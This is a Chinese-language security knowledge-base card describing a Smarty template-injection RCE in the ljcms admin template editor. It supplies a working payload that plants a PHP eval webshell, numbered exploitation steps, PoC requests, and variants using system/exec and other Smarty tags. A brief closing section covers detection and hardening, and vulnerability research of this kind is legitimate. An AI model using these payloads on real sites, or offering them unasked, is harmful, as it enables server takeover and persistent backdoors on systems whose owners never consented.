---
id: web-generic-ssti-ljcms-admin-template-smarty-file-put-contents
title: ljcms 后台模板编辑写 Smarty 模板 RCE：allow_php_tag=false 仍可用 {if file_put_contents(...)} 落 shell
type: scenario
domain: web
path: web/generic/ssti
technique: ljcms-template-editor-smarty-if-function-rce
tags:
- web
- ssti
- smarty
- cms
- php
- template-injection
- ljcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V901
  verified_at: '2026-11-17T11:55:01+08:00'
  notes: 已对照原文与图12-17核对：TPL 类 left_label='<!--{'/right_label='}-->'/allow_php_tag=false（图15）、action_saveedit 调 doEdit（图13）、doEdit 拼 tpl/templates/.$nonce_templet.$file 后 XFile::writeFile（图14）、about_detail.tpl 写入 <!--{if file_put_contents('shell.php','<?php eval($_GET[1]);?>')}--><!--{/if}-->（图12）、访问关于我们触发（图16）、/shell.php?1=phpinfo() 执行（图17）均吻合；原文称 smarty 非最新版可直接打，卡片未猜具体版本、affected_versions 留空。未实测。
url: /docs/web/generic/ssti/web-generic-ssti-ljcms-admin-template-smarty-file-put-contents/
draft: false
kb_aliases:
- ljcms 模板注入
- ljcms Smarty RCE
- allow_php_tag false 绕过
- about_detail.tpl 写 shell
- <!--{if file_put_contents}-->
---

## 一句话结论

ljcms 使用内置旧版 Smarty 渲染模板，虽然把分隔符改为 `<!--{ ... }-->` 并设置 `allow_php_tag=false` 禁用 PHP 标签，但 `{if ...}` 条件仍会被编译成 PHP 表达式求值；管理员在后台模板编辑中向 `tpl/templates/demo/about_detail.tpl` 写入 `<!--{if file_put_contents('shell.php','<?php eval($_GET[1]);?>')}--><!--{/if}-->`，保存后访问前台「关于我们」页面即触发，在 Web 根目录生成可执行 shell.php。

## 原理

- **模板引擎**：`source/core` 引入 `source/core/smarty/class.smarty.php` 的旧版 Smarty；`TPL` 类设置 `left_label='<!--{'`、`right_label='}-->'`、`allow_php_tag=false`。`allow_php_tag` 只禁用 `{php}` 标签，并不等于沙箱：`{if <expr>}` 会被编译为 `if (<expr>)` 的 PHP 代码，表达式里的 PHP 函数调用照常执行。
- **写入链路**：后台模板管理 `template.php` 的 `action_saveedit()` 读取 `id` 与 `content`，调用 `model('template')->doEdit($id,$content)`；`doEdit()` 中 `$filepath='tpl/templates/'.$nonce_templet.$file;`，`$content=$this->_deCode($content)` 后 `XFile::writeFile($filepath,$content)`，直接把攻击者内容写入 .tpl（无语法/白名单校验）。
- **触发链路**：前台「关于我们」页渲染 `about_detail.tpl` 时，Smarty 编译模板并执行 `{if file_put_contents(...)}`，PHP 函数把 `<?php eval($_GET[1]);?>` 写入当前工作目录（Web 根）的 shell.php。
- **为什么标签变化不防**：改分隔符只是防冲突/防误解析，模板表达式仍由 Smarty 编译成 PHP；禁用 `{php}` 后仍有大量标签（`{if}`/`{assign}`/`{function}` 等）可求值任意 PHP 表达式，安全前提应是开启 Smarty Security Policy 与白名单函数，而不是仅关 PHP 标签。

## 触发条件

- 攻击者已取得 ljcms 后台管理员权限（模板编辑属后台功能）。
- `tpl/templates/` 与 Web 根可写，PHP 进程对目录有写权限。
- 目标使用未开启安全策略的旧版 Smarty，且未对模板内容做过滤。
- 存在会渲染被修改模板的前台页面（如「关于我们」）。

## 利用步骤

1. 登录 ljcms 后台，进入模板管理，选择 `tpl/templates/demo/about_detail.tpl` 编辑。
2. 在模板内容中插入 `<!--{if file_put_contents('shell.php','<?php eval($_GET[1]);?>')}--><!--{/if}-->` 并保存（`action_saveedit` → `doEdit` → `XFile::writeFile`）。
3. 访问前台调用该模板的页面（如首页「关于我们」）触发编译执行。
4. 访问 `http://target/shell.php?1=phpinfo();` 验证命令执行，之后可换成任意 webshell。
5. 若 shell 位置/权限不符，可在表达式中改用绝对路径或其它写入函数（`fwrite`、`copy` 等），也可直接 `{if system(...)}` 回显命令。

## PoC

模板注入内容（写入 about_detail.tpl）：

```smarty
<!--{if file_put_contents('shell.php','<?php eval($_GET[1]);?>')}--><!--{/if}-->
```

触发与验证：

```text
GET http://target/  → 点击「关于我们」/ 对应模板渲染页
GET http://target/shell.php?1=phpinfo();   → 执行 phpinfo，确认 RCE
```

## 变体与关联

- Smarty 直接 RCE 与沙箱绕过见 [[web-generic-ssti-smarty-direct-rce-v4-v5-bypass]]、[[web-generic-ssti-smarty-disable-security-template-object-function-tag-rce]]；后台模板编辑型 Smarty 注入见 [[web-generic-ssti-otcms-admin-template-smarty-rce]]。
- 同 CMS 的前置入口：SQL 注入读管理员密码见 [[web-generic-sqli-ljcms-user-orderpay-ordernum-id-injection]]；OA 上传见 [[web-generic-file-upload-ljcms-oa-popup-upload-php-webshell]]。
- 变体：模板插件的写入函数不限于 `file_put_contents`，`{if}` 中可直接 `system/exec` 回显；也可用 `{assign var=x value=...}` 或 `{function}` 等标签承载表达式。
- 变体：`allow_php_tag=false` 的同类 CMS 均可尝试 `{if 函数()}`/`{literal}` 外的表达式标签，判断是否真正启用 Security Policy。

## 检测与防御

- 生产环境禁用后台在线模板编辑，或将其限制在受控维护窗口并加二次认证。
- Smarty 开启 Security Policy（白名单函数、禁止 PHP 函数），升级到安全版本；不要仅依赖 `allow_php_tag=false`。
- 监控 `tpl/templates/` 与 Web 根新增/修改文件（重点 `.tpl`、`.php`），文件完整性校验；检测模板内容中的 `file_put_contents/system/eval` 等关键字。
- 后台账号强口令、最小权限；结合 SQL 注入/上传等前置漏洞的修复，避免管理员凭据被获取。
